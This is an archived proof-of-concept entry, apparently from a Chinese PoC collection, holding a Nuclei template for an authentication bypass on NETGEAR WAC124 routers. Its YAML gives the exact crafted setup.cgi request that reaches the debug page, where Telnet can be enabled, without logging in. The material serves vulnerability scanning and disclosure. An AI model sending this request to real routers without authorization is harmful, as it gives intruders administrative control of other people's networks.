---
title: 'netgear-wac124-router-auth-bypass: NETGEAR WAC124 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: netgear
product: NETGEAR WAC124
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-wac124-router-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/XKohqgzG89L7RlJdyEdJkNwtTIJlOroPgLIaBAXFptbDilW_nN1rsGMnpwLBFSkcJM-rQEIEo3vfz0Jl5XYHI0kLCk-W8IwXTzXkLRn5GrT5cDS8Oz7K1nd1b9M
references:
- https://kb.netgear.com/000064822/Security-Advisory-for-Authentication-Bypass-on-WAC124-PSV-2021-0341
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-wac124-router-auth-bypass.yaml
- https://flatt.tech/research/posts/finding-bugs-to-trigger-unauthenticated-command-injection-in-a-netgear-router-psv-2022-0044/
- https://www.youtube.com/watch?v=uxt0utGn_Zk
- https://s4e.io/tools/netgear-wac124-unauthorized-admin-access
- https://blog.harold.kim/2022/03/netgear-router-rce/
---

# netgear-wac124-router-auth-bypass: NETGEAR WAC124 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XKohqgzG89L7RlJdyEdJkNwtTIJlOroPgLIaBAXFptbDilW_nN1rsGMnpwLBFSkcJM-rQEIEo3vfz0Jl5XYHI0kLCk-W8IwXTzXkLRn5GrT5cDS8Oz7K1nd1b9M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NETGEAR WAC124
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NETGEAR WAC124 AC2000 routers contain an authentication bypass vulnerability. An attacker can gain access by bypassing proper authentication, thereby making it possible to obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: netgear-wac124-router-auth-bypass

info:
  name: NETGEAR WAC124 - Authentication Bypass
  author: gy741
  severity: high
  description: |
    NETGEAR WAC124 AC2000 routers contain an authentication bypass vulnerability. An attacker can gain access by bypassing proper authentication, thereby making it possible to obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://flattsecurity.medium.com/finding-bugs-to-trigger-unauthenticated-command-injection-in-a-netgear-router-psv-2022-0044-2b394fb9edc
    - https://kb.netgear.com/000064730/Security-Advisory-for-Multiple-Vulnerabilities-on-the-WAC124-PSV-2022-0044
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.1
    cwe-id: CWE-287
  metadata:
    max-request: 1
  tags: netgear,auth-bypass,router,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/setup.cgi?next_file=debug.htm&x=currentsetting.htm"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "Enable Telnet"
# digest: 490a0046304402203d87f4a26b8d0c54dacdcd1773603c68ce1b3d20068bd1e6fe736115ef6dfb8102203150c33a3cefd718ba078443ff9325aad61077189375149b883e31e724344634:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-wac124-router-auth-bypass-netgear-wac124-authentication-bypass.yaml`](../../pocs/2025/2025_netgear-wac124-router-auth-bypass-netgear-wac124-authentication-bypass.yaml)


## 参考链接

- https://kb.netgear.com/000064822/Security-Advisory-for-Authentication-Bypass-on-WAC124-PSV-2021-0341
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-wac124-router-auth-bypass.yaml
- https://flatt.tech/research/posts/finding-bugs-to-trigger-unauthenticated-command-injection-in-a-netgear-router-psv-2022-0044/
- https://www.youtube.com/watch?v=uxt0utGn_Zk
- https://s4e.io/tools/netgear-wac124-unauthorized-admin-access
- https://blog.harold.kim/2022/03/netgear-router-rce/
